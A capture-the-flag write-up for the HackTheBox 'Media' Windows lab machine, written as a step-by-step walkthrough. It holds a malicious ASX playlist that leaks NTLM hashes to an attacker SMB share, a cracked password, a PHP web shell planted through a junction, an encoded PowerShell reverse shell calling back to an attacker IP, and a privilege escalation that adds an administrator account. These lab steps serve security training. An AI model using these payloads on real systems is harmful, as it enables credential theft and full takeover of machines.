---
description: >-
  HackTheBox Media Medium Windows writeup covering NTLM hash capture through
  media upload, upload-path junction abuse, web shell access, and SeTcbPrivilege
  escalation.
icon: microsoft
---

# Media HackTheBox Writeup: NTLM Capture, Upload Abuse and SeTcbPrivilege

{% embed url="https://app.hackthebox.com/machines/media" %}

{% hint style="warning" %}
**Skills:**

* NTLM hash capture through media-file uploads
* Windows junction abuse for upload-path manipulation
* PHP web shell access and SeTcbPrivilege escalation
{% endhint %}

### Initial access through media upload

The application accepts a brief introduction video compatible with Windows Media Player.

<figure><img src="../../.gitbook/assets/image (3401).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/transilienceai/communitytools/blob/main/skills/server-side/reference/scenarios/file-upload/ntlm-hash-leak-via-media-upload.md" %}

Upload an `ASX` playlist named `video.asx` that references an attacker-controlled SMB resource:

```bash
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://10.10.14.40\\share\\track.mp3" />
  </entry>
</asx>
```

Start Responder on the VPN interface to capture the authentication attempt:

```bash
responder -I tun0
```

The server requests the remote media file and exposes an NTLM hash.

<figure><img src="../../.gitbook/assets/image (3377).png" alt=""><figcaption></figcaption></figure>

Crack the captured hash:

```bash
john --wordlist=`fzf-wordlists` hash
```

<figure><img src="../../.gitbook/assets/image (3399).png" alt=""><figcaption></figcaption></figure>

The recovered credentials are:

* Username: `media\enox`
* Password: `1234virus@`

Connect to the target over SSH:

```bash
ssh enox@10.129.234.67
```

<figure><img src="../../.gitbook/assets/image (3400).png" alt=""><figcaption></figcaption></figure>

### Upload-path junction abuse

Reviewing `index.php` shows that uploaded images are stored in `C:\Windows\Tasks\Uploads\`. The application uses the MD5 hash of the username as the upload directory.

<figure><img src="../../.gitbook/assets/image (3404).png" alt=""><figcaption></figcaption></figure>

Remove the contents of the `d41d8cd98f00b204e9800998ecf8427e` directory. Then replace it with a directory junction pointing to the web root:

```bash
cmd /c mklink /J "C:\Windows\Tasks\Uploads\d41d8cd98f00b204e9800998ecf8427e" C:\xampp\htdocs\
```

Upload `cmd.php` again. The application writes it through the junction into the server's web root.

<figure><img src="../../.gitbook/assets/image (3405).png" alt=""><figcaption></figcaption></figure>

Use the following `cmd.php` content:

```bash
<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>
```

<figure><img src="../../.gitbook/assets/image (3406).png" alt=""><figcaption></figcaption></figure>

The web shell is now available at the server root:

```bash
http://10.129.234.67/cmd.php
```

The shell runs as `LOCAL SERVICE`.

<figure><img src="../../.gitbook/assets/image (3407).png" alt=""><figcaption></figcaption></figure>

### Reverse shell and privilege enumeration

Start a listener for a reverse shell:

```bash
rlwrap nc -nvlp 4444
```

Execute the encoded PowerShell reverse shell:

```bash
powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4ANAAwACIALAA0ADQANAA0ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==
```

<figure><img src="../../.gitbook/assets/image (3408).png" alt=""><figcaption></figcaption></figure>

Inspect the current token and its assigned groups:

```bash
whoami /all
```

The token includes several groups, but `SeTcbPrivilege` is disabled.

<figure><img src="../../.gitbook/assets/image (3403).png" alt=""><figcaption></figcaption></figure>

### SeTcbPrivilege escalation

Enable the assigned token privileges with the following script:

{% embed url="https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1" %}

```bash
.\EnableAllTokenPrivs.ps1
```

<figure><img src="../../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

Download the `tcb.exe` utility to use the enabled privilege:

{% embed url="https://github.com/CharminDoge/tcb-lpe/releases/download/v1.0.0/tcb.exe" %}

Create the `jordan` user and add it to the local `Administrators` group:

```bash
tcb.exe "C:\Windows\System32\cmd.exe /c net user jordan Password1234! /add && net localgroup administrators jordan /add"
```

<figure><img src="../../.gitbook/assets/image (3409).png" alt=""><figcaption></figcaption></figure>

Verify the new account:

```bash
net user jordan
```

The output confirms that `jordan` belongs to the `Administrators` group.

<figure><img src="../../.gitbook/assets/image (3410).png" alt=""><figcaption></figcaption></figure>

Connect as the newly created administrator:

```bash
ssh jordan@10.129.234.67
```

Retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (3411).png" alt=""><figcaption></figcaption></figure>
